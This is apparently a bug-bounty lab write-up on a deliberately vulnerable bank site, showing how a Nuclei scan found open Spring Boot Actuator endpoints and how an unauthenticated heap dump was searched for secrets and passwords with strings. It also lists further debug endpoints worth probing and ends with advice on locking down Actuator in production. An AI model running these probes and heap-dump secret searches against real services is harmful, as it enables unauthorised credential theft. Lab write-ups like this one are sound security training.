---
title: "Wiz Masterclass: Breaking into a Major Bank"
subtitle: "Bug Bounty Masterclass · Case study 8 · Spring Boot Actuator Heapdump"
date: 2026-12-16T12:00:00+01:00
description: "Nuclei found Spring Boot actuator endpoints open on a bank's web app. The heapdump download contained a secret in memory."
tags: ["wiz", "bug-bounty", "case-study", "springboot", "actuator", "heapdump"]
aliases: ["/posts/wiz-breaking-into-major-bank/"]
draft: false
---
|  |  |
| --- | --- |
| **Source** | Wiz Bug Bounty Masterclass |
| **Challenge** | 8 — Breaking into a Major Bank |
| **Category** | Exposed debug endpoint |
| **Skills** | Nuclei, Spring Boot Actuator, heap analysis |

## Overview

The challenge is about debugging endpoints left open in production. The bank's web app was a Spring Boot application with Actuator enabled.

## Finding Actuator

I ran the Spring Boot templates in Nuclei against the target:

```bash
echo "https://bank.bugbountymasterclass.com" | nuclei \
  -t ~/nuclei-templates/ -tags springboot
```

The scan found `/actuator` and a list of exposed endpoints:

```text
heapdump, env, configprops, beans, mappings, threaddump, metrics, loggers
```

`heapdump` stood out. A heap dump is the application's memory written to a file.

## Downloading the heapdump

I opened the endpoint:

```text
https://bank.bugbountymasterclass.com/actuator/heapdump
```

The server returned a large binary file. I downloaded it and searched it with `strings`:

```bash
strings heapdump | grep -i "secret"
strings heapdump | grep -i "password"
```

A heap dump contains objects that were in memory, including configuration values, tokens and other sensitive strings. The challenge flag was stored in the heap, so a simple `strings` search found it.

## Why this works

Spring Boot Actuator is useful in development and dangerous in production. `heapdump` does not require a login on a misconfigured app.

If a secret was loaded into memory, it may be in the dump. Even without the flag, this would expose credentials and internal data.

## What I take from it

- Run the Spring Boot Nuclei templates on Java applications.
- Check `/actuator`, `/actuator/env`, `/actuator/heapdump`, `/actuator/mappings` and `/jolokia` if present.
- Heap dumps can be huge. Use `strings` with targeted grep patterns instead of trying to read the whole file.
- In production, Actuator should be disabled or locked behind authentication and a management network.

## What I'd do differently next time

I would also check `/actuator/env` and `/actuator/configprops` for secrets before downloading the heapdump. Sometimes the answer is in plain text and much smaller.
